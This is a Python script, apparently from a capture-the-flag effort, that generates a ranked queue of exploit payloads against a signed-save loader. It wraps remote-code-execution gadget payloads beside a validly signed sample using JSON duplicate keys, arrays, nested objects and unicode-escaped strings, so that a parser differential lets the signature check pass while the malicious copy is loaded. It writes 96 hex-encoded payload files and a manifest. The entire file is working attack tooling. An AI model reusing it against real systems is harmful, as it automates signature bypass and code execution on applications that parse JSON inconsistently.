#!/usr/bin/env python3
"""Build a compact queue for inner JSON parser differentials."""
from __future__ import annotations

import binascii
import hashlib
import importlib.util
import json
import re
import sys
import time
from pathlib import Path
from typing import Any

HERE = Path(__file__).resolve().parent
ORACLE = HERE / "live_logic_bypass_oracle.py"
OUT_ROOT = HERE / "inner-json-payloads"


def load_oracle():
    spec = importlib.util.spec_from_file_location("live_logic_bypass_oracle", ORACLE)
    mod = importlib.util.module_from_spec(spec)
    sys.modules[spec.name] = mod
    assert spec.loader is not None
    spec.loader.exec_module(mod)
    return mod


def safe(text: str) -> str:
    return re.sub(r"[^A-Za-z0-9_.-]+", "_", text)[:180]


def latest_b64_files() -> list[Path]:
    files: list[Path] = []
    for root_name in ("rce-gadget-output", "manual-minimal-gadget-output"):
        dirs = sorted((HERE / root_name).glob("*/remote_flag"))
        if dirs:
            files.extend(sorted(dirs[-1].glob("*.b64.txt")))
    if not files:
        raise SystemExit("no remote_flag b64 files found; run RCE gadget builders first")
    return files


def outer_hex(inner: bytes) -> bytes:
    return binascii.hexlify(inner)


def js(s: bytes) -> bytes:
    return json.dumps(s.decode("ascii"), separators=(",", ":")).encode("ascii")


def unicode_escape_json_string(s: bytes) -> bytes:
    return b'"' + b"".join(f"\\u{byte:04x}".encode("ascii") for byte in s) + b'"'


def obj_pair(payload_key: bytes, digest_key: bytes, b64_value: bytes, digest_value: bytes, escaped: bool = False) -> bytes:
    value = unicode_escape_json_string(b64_value) if escaped else js(b64_value)
    return b'"' + payload_key + b'":' + value + b',"' + digest_key + b'":' + js(digest_value)


def score(rec: dict[str, Any]) -> int:
    variant = str(rec.get("rce_variant", ""))
    pattern = str(rec.get("pattern", ""))
    value = 0
    if "subprocess_getoutput" in variant:
        value += 180
    if "flagonly" in variant:
        value += 120
    if "noeval" in variant:
        value += 90
    if "manual_noeval" in variant:
        value += 90
    if variant.startswith("p0_"):
        value += 70
    if "_state" in variant:
        value += 35
    if pattern in {"duplicate_valid_then_rce", "escaped_duplicate_valid_then_rce", "array_valid_then_rce"}:
        value += 70
    if pattern in {"duplicate_rce_then_valid", "array_rce_then_valid"}:
        value += 35
    if "escaped" in pattern:
        value += 40
    value -= int(rec.get("body_len", 0)) // 500
    return value


def feature_keys(rec: dict[str, Any]) -> list[str]:
    variant = str(rec.get("rce_variant", ""))
    return [
        f"pattern:{rec.get('pattern')}",
        f"fieldset:{rec.get('fieldset')}",
        "style:subprocess_getoutput" if "subprocess_getoutput" in variant else "",
        "style:manual" if "manual_noeval" in variant else "",
        "style:p0" if variant.startswith("p0_") else "",
        "style:state" if "_state" in variant else "",
        "style:flagonly" if "flagonly" in variant else "",
    ]


def make_records(valid_b64: bytes, valid_digest: bytes, rce_b64: bytes) -> list[tuple[str, str, bytes]]:
    fieldsets = [
        ("save_digest", b"save", b"digest"),
        ("payload_sig", b"payload", b"sig"),
        ("data_hash", b"data", b"hash"),
    ]
    rows: list[tuple[str, str, bytes]] = []
    for fieldset, payload_key, digest_key in fieldsets:
        valid_pair = obj_pair(payload_key, digest_key, valid_b64, valid_digest)
        rce_pair = obj_pair(payload_key, digest_key, rce_b64, valid_digest)
        rce_escaped_pair = obj_pair(payload_key, digest_key, rce_b64, valid_digest, escaped=True)
        rows.extend(
            [
                ("duplicate_valid_then_rce", fieldset, b"{" + valid_pair + b"," + rce_pair + b"}"),
                ("duplicate_rce_then_valid", fieldset, b"{" + rce_pair + b"," + valid_pair + b"}"),
                ("escaped_duplicate_valid_then_rce", fieldset, b"{" + valid_pair + b"," + rce_escaped_pair + b"}"),
                ("escaped_duplicate_rce_then_valid", fieldset, b"{" + rce_escaped_pair + b"," + valid_pair + b"}"),
                ("array_valid_then_rce", fieldset, b"[{" + valid_pair + b"},{" + rce_pair + b"}]"),
                ("array_rce_then_valid", fieldset, b"[{" + rce_pair + b"},{" + valid_pair + b"}]"),
                (
                    "nested_current_next",
                    fieldset,
                    b'{"current":{' + valid_pair + b'},"next":{' + rce_pair + b'},"active":"next"}',
                ),
                (
                    "nested_next_current",
                    fieldset,
                    b'{"next":{' + rce_pair + b'},"current":{' + valid_pair + b'},"active":"current"}',
                ),
            ]
        )
    rows.extend(
        [
            (
                "json_strings_valid_then_rce_inner",
                "inner",
                b'{"save":' + js(valid_b64 + valid_digest) + b',"next":' + js(rce_b64 + valid_digest) + b"}",
            ),
            (
                "json_strings_rce_then_valid_inner",
                "inner",
                b'{"save":' + js(rce_b64 + valid_digest) + b',"next":' + js(valid_b64 + valid_digest) + b"}",
            ),
            (
                "escaped_string_valid_then_rce_inner",
                "inner",
                b'{"save":' + js(valid_b64 + valid_digest) + b',"next":' + unicode_escape_json_string(rce_b64 + valid_digest) + b"}",
            ),
        ]
    )
    return rows


def main() -> int:
    oracle = load_oracle()
    sample = oracle.SAMPLES[5]
    valid_b64 = sample["b64"].encode("ascii")
    valid_digest = sample["digest"].encode("ascii")

    candidates: list[dict[str, Any]] = []
    for variant_path in latest_b64_files():
        variant_name = variant_path.stem.replace(".b64", "")
        rce_b64 = variant_path.read_bytes().strip()
        for pattern_name, fieldset, inner in make_records(valid_b64, valid_digest, rce_b64):
            body = outer_hex(inner)
            candidates.append(
                {
                    "label": safe(f"{len(candidates):05d}_{pattern_name}_{fieldset}_{variant_name}.bak"),
                    "body": body,
                    "loader_target": "rce_inner_json",
                    "rce_variant": variant_name,
                    "pattern": pattern_name,
                    "fieldset": fieldset,
                    "inner_len": len(inner),
                    "body_len": len(body),
                    "body_sha256": hashlib.sha256(body).hexdigest(),
                    "note": "valid signed sample and RCE base64 are encoded as JSON duplicate keys, arrays, nested objects, or escaped strings",
                }
            )

    candidates.sort(key=lambda rec: (-score(rec), rec["body_len"], rec["label"]))
    selected: list[dict[str, Any]] = []
    covered = set()
    selected_hashes = set()
    required = {key for rec in candidates for key in feature_keys(rec) if key}
    for rec in candidates:
        rec_hash = rec["body_sha256"]
        if rec_hash in selected_hashes:
            continue
        gain = len({key for key in feature_keys(rec) if key and key not in covered})
        if gain or len(selected) < 64:
            selected.append(rec)
            selected_hashes.add(rec_hash)
            covered.update(key for key in feature_keys(rec) if key)
        if len(selected) >= 96 and covered >= required:
            break
    for rec in candidates:
        if len(selected) >= 96:
            break
        if rec["body_sha256"] in selected_hashes:
            continue
        selected.append(rec)
        selected_hashes.add(rec["body_sha256"])

    out_dir = OUT_ROOT / time.strftime("%Y%m%d-%H%M%S")
    payload_dir = out_dir / "payloads"
    payload_dir.mkdir(parents=True, exist_ok=True)
    manifest_rows = []
    for idx, rec in enumerate(selected, 1):
        dst = payload_dir / rec["label"]
        dst.write_bytes(rec.pop("body"))
        rec["selected_file"] = str(dst.relative_to(HERE))
        rec["inner_json_rank"] = idx
        rec["inner_json_score"] = score(rec)
        manifest_rows.append(rec)

    counts: dict[str, dict[str, int]] = {"patterns": {}, "fieldsets": {}, "variants": {}}
    for rec in manifest_rows:
        for bucket, key in (
            ("patterns", str(rec.get("pattern"))),
            ("fieldsets", str(rec.get("fieldset"))),
            ("variants", str(rec.get("rce_variant"))),
        ):
            counts[bucket][key] = counts[bucket].get(key, 0) + 1

    manifest = {
        "sample_id": sample["id"],
        "sample_digest": sample["digest"],
        "candidate_count": len(candidates),
        "selected_count": len(manifest_rows),
        "coverage_feature_count": len(covered),
        "required_feature_count": len(required),
        "counts": counts,
        "selected": manifest_rows,
    }
    (out_dir / "manifest.json").write_text(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True), encoding="utf-8")
    print(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True))
    return 0 if manifest_rows else 1


if __name__ == "__main__":
    raise SystemExit(main())
